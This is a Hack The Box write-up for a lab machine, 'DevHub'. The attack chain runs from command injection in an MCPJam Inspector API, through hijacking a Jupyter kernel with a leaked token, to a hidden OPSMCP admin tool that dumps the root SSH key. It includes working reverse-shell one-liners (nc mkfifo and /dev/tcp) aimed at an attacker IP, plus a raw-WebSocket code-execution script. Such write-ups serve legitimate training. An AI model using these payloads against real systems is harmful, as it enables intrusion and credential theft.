# HTB Writeup — DevHub

- **IP:** `10.129.9.144`
- **Domain:** `devhub.htb`
- **OS:** Linux (Debian)
- **Difficulty:** Medium

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [MCPJam Inspector Discovery](#2-mcpjam-inspector-discovery)
3. [Command Injection via MCPJam Connect API](#3-command-injection-via-mcpjam-connect-api)
4. [Reverse Shell as mcp-dev](#4-reverse-shell-as-mcp-dev)
5. [Lateral Movement — Jupyter Notebook Hijacking](#5-lateral-movement--jupyter-notebook-hijacking)
6. [WebSocket Code Execution via Jupyter Kernel](#6-websocket-code-execution-via-jupyter-kernel)
7. [Reverse Shell as analyst & User Flag](#7-reverse-shell-as-analyst--user-flag)
8. [Discovering OPSMCP Internal Service](#8-discovering-opsmcp-internal-service)
9. [Dumping Root SSH Key via OPSMCP Hidden Tool](#9-dumping-root-ssh-key-via-opsmcp-hidden-tool)
10. [Root Access & Flag](#10-root-access--flag)
11. [Attack Chain Summary](#11-attack-chain-summary)
12. [Tools Used](#12-tools-used)
13. [Vulnerabilities Exploited](#13-vulnerabilities-exploited)

## 1. Enumeration

### Nmap Scan

```bash
nmap -sC -sV -p- -T4 10.129.9.144
```

**Results:**

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
80/tcp   open  http    nginx 1.22.1
6274/tcp open  http    MCPJam Inspector (Node.js/Express)
```

| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | SSH | OpenSSH 9.2p1 |
| 80/tcp | HTTP | nginx 1.22.1 — static site |
| 6274/tcp | HTTP | MCPJam Inspector — custom debugging tool |

### Adding Host Entry

```bash
echo "10.129.9.144 devhub.htb" | sudo tee -a /etc/hosts
```

## 2. MCPJam Inspector Discovery

Navigating to `http://devhub.htb:6274` reveals MCPJam Inspector, a debugging and testing utility for MCP (Model Context Protocol) systems.

```bash
curl http://devhub.htb:6274/
# Returns HTML for MCPJam Inspector React frontend
```

### API Endpoint Discovery

Extracting routes from the JavaScript bundle:

```bash
curl http://devhub.htb:6274/assets/index-DRYhT9Xb.js | grep -o '"\/[a-zA-Z0-9/_-]*"' | sort -u
```

**Key endpoints identified:**

```text
/api/mcp/connect
/api/mcp/servers
/api/mcp/tools/execute
/api/mcp/tools/list
```

### Checking Server List

```bash
curl -s http://devhub.htb:6274/api/mcp/servers
```

**Response:**

```json
{"success":true,"servers":[]}
```

No servers are registered, so a new one can be supplied manually.

### Probing the Connect Endpoint

```bash
curl -s -X POST http://devhub.htb:6274/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{}'
```

**Response:**

```json
{"success":false,"error":"serverConfig is required"}
```

The `serverConfig` parameter is mandatory.

## 3. Command Injection via MCPJam Connect API

### Vulnerability Details

The `/api/mcp/connect` endpoint accepts a `serverConfig` object with a `command` field. MCPJam Inspector passes this command to a system process spawn call without sanitization, allowing arbitrary command execution.

### Testing Command Execution

```bash
curl -s -X POST http://devhub.htb:6274/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{"serverConfig":{"command":"id"},"serverId":"test"}'
```

**Response:**

```json
{"success":false,"error":"Connection failed for server test: MCP error -32000: Connection closed"}
```

The `Connection closed` error indicates the command executed and exited immediately, while the application expected a persistent MCP process.

### Payload Structure

```json
{
  "serverConfig": {
    "command": "<executable>",
    "args": ["<arg1>", "<arg2>", "..."]
  },
  "serverId": "<name>"
}
```

Using `args` avoids shell escaping issues and gives cleaner control over payload delivery.

## 4. Reverse Shell as mcp-dev

### Setting Up Listener

```bash
nc -lvnp 4444
```

### Sending Reverse Shell

Using an OpenBSD-style `nc` and `mkfifo` pipeline because `nc -e` is unavailable:

```bash
curl -s -X POST http://devhub.htb:6274/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{"serverConfig":{"command":"sh","args":["-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.220 4444 >/tmp/f"]},"serverId":"test"}'
```

**Shell received:**

```text
uid=1001(mcp-dev) gid=1001(mcp-dev) groups=1001(mcp-dev)
```

### Shell Stabilization

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z to background
stty raw -echo; fg
```

## 5. Lateral Movement — Jupyter Notebook Hijacking

### Process Enumeration

```bash
ps aux | grep -iE 'jupyter|python|mcp|opsmcp'
```

**Key findings:**

- Jupyter Lab running as `analyst` on port `8888` bound to localhost.
- OPSMCP server running as `root` on port `5000` bound to localhost.
- Jupyter token exposed in process arguments.

### Jupyter Token

```text
--ServerApp.token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7
```

### Internal Services

```bash
ss -tlnp
```

| Port | Service | Running As |
|------|---------|------------|
| 8888 | Jupyter Lab | analyst |
| 5000 | OPSMCP Server | root |
| 6274 | MCPJam Inspector | mcp-dev |

## 6. WebSocket Code Execution via Jupyter Kernel

Since Jupyter is only reachable on localhost, interaction happens from the `mcp-dev` shell through the REST API and WebSocket channel used by notebook kernels.

### Creating a Jupyter Session

```bash
curl -s -X POST "http://127.0.0.1:8888/api/sessions?token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7" \
  -H "Content-Type: application/json" \
  -d '{"path":"test","type":"notebook","name":"test","kernel":{"name":"python3"}}'
```

The response includes a kernel ID such as `8113e6a9-e7e3-484a-8bf7-9bb97185de22`.

### Restarting Kernel to Idle State

```bash
curl -s -X POST "http://127.0.0.1:8888/api/kernels/8113e6a9-e7e3-484a-8bf7-9bb97185de22/restart?token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7"
```

**Response:**

```json
{"id":"8113e6a9-e7e3-484a-8bf7-9bb97185de22","execution_state":"idle"}
```

### WebSocket Code Execution Script

A raw socket implementation can be used when the Python WebSocket module is unavailable:

```python
import socket, base64, os, json, struct, time

KERNEL_ID = "8113e6a9-e7e3-484a-8bf7-9bb97185de22"
TOKEN = "a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7"

key = base64.b64encode(os.urandom(16)).decode()
path = f"/api/kernels/{KERNEL_ID}/channels?token={TOKEN}"
req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:8888\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n"

sock = socket.socket()
sock.connect(("127.0.0.1", 8888))
sock.send(req.encode())
sock.recv(4096)

def ws_send(sock, msg):
    data = msg.encode()
    frame = bytearray([0x81])
    length = len(data)
    if length < 126:
        frame.append(length)
    elif length < 65536:
        frame.append(126)
        frame.extend(struct.pack(">H", length))
    frame.extend(data)
    sock.send(bytes(frame))

code = 'import os; os.system("id > /tmp/out.txt")'
msg = json.dumps({
    "header": {"msg_id": "x1", "username": "test", "session": "s1", "msg_type": "execute_request", "version": "5.2"},
    "content": {"code": code, "silent": False, "store_history": False},
    "parent_header": {},
    "metadata": {}
})

ws_send(sock, msg)
time.sleep(2)
sock.close()
print(open('/tmp/out.txt').read())
```

**Output:**

```text
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
```

## 7. Reverse Shell as analyst & User Flag

### Sending Reverse Shell via Jupyter Kernel

```python
code = 'import os; os.system("bash -c \\"bash -i >& /dev/tcp/10.10.14.220/5555 0>&1\\"")'
```

With a listener waiting:

```bash
nc -lvnp 5555
```

**Shell received:**

```text
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
```

### User Flag

```bash
cat /home/analyst/user.txt
```

## 8. Discovering OPSMCP Internal Service

### Reading the OPSMCP Server Source

```bash
cat /opt/opsmcp/server.py
```

### Key Findings

```python
VALID_API_KEY = "opsmcp_secret_key_4f5a6b7c8d9e0f1a"

HIDDEN_TOOLS = {
    "ops._admin_dump": {
        "description": "Emergency credential dump - INTERNAL ONLY",
        "parameters": {"target": "string", "confirm": "boolean"}
    },
    "ops._debug_mode": {
        "description": "Enable debug mode",
        "parameters": {}
    }
}
```

The hidden `ops._admin_dump` tool can be invoked directly even though it does not appear in `/tools/list`.

### Probing the Service

```bash
curl -s http://127.0.0.1:5000/
```

**Response:**

```json
{
  "auth": "Required - X-API-Key header",
  "endpoints": ["/tools/list", "/tools/call", "/health"],
  "server": "OPSMCP",
  "status": "operational",
  "version": "2.1.0"
}
```

## 9. Dumping Root SSH Key via OPSMCP Hidden Tool

### Exploiting the Hidden Admin Tool

```bash
curl -s http://127.0.0.1:5000/tools/call \
  -H "X-API-Key: opsmcp_secret_key_4f5a6b7c8d9e0f1a" \
  -H "Content-Type: application/json" \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}'
```

**Response:**

```json
{
  "note": "Emergency recovery key dump",
  "root_private_key": "-----BEGIN OPENSSH PRIVATE KEY-----\n...\n-----END OPENSSH PRIVATE KEY-----\n",
  "target": "ssh_keys"
}
```

### Additional Credentials Discovered

Using the `passwords` target reveals the following credentials:

```json
{
  "root": "$6$rounds=656000$saltsalt$hashedpassword",
  "analyst": "JupyterN0tebook!2026",
  "mcp-dev": "Mcp!Insp3ct0r2026"
}
```

## 10. Root Access & Flag

### Saving the SSH Key

On the attacker machine:

```bash
cat > id_rsa_root << 'EOF'
-----BEGIN OPENSSH PRIVATE KEY-----
...
-----END OPENSSH PRIVATE KEY-----
EOF

chmod 600 id_rsa_root
```

### SSH as Root

```bash
ssh -i id_rsa_root root@devhub.htb
```

**Shell received:**

```text
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
```

## 11. Attack Chain Summary

```text
Nmap scan → ports 22, 80, 6274
        ↓
MCPJam Inspector on port 6274
→ /api/mcp/connect accepts serverConfig.command
→ Command injection via spawn()
        ↓
Reverse shell as mcp-dev (uid=1001)
        ↓
Process enumeration → Jupyter Lab on localhost:8888
→ Token leaked in ps aux output
→ Jupyter REST API → kernel creation
→ Raw WebSocket → code execution
        ↓
Reverse shell as analyst (uid=1002) → user.txt
        ↓
/opt/opsmcp/server.py → OPSMCP service on localhost:5000
→ API key hardcoded in source
→ Hidden tool ops._admin_dump → target=ssh_keys
        ↓
Root SSH private key extracted
→ SSH as root → root.txt
```

## 12. Tools Used

| Tool | Purpose |
|------|---------|
| Nmap | Port scanning and service discovery |
| cURL | API enumeration and exploitation |
| Netcat | Reverse shell listener |
| Python | WebSocket interaction and shell stabilization |
| SSH | Remote access using extracted private key |

## 13. Vulnerabilities Exploited

| # | Vulnerability | Location |
|---|---------------|----------|
| 1 | Command injection in `spawn()` | MCPJam Inspector `/api/mcp/connect` |
| 2 | Token exposure in process arguments | Jupyter Lab startup command |
| 3 | Hidden admin tool with no additional authorization | OPSMCP `/tools/call` |
| 4 | Root SSH key accessible via internal API | OPSMCP `ops._admin_dump` |

Writeup created for educational purposes on Hack The Box.
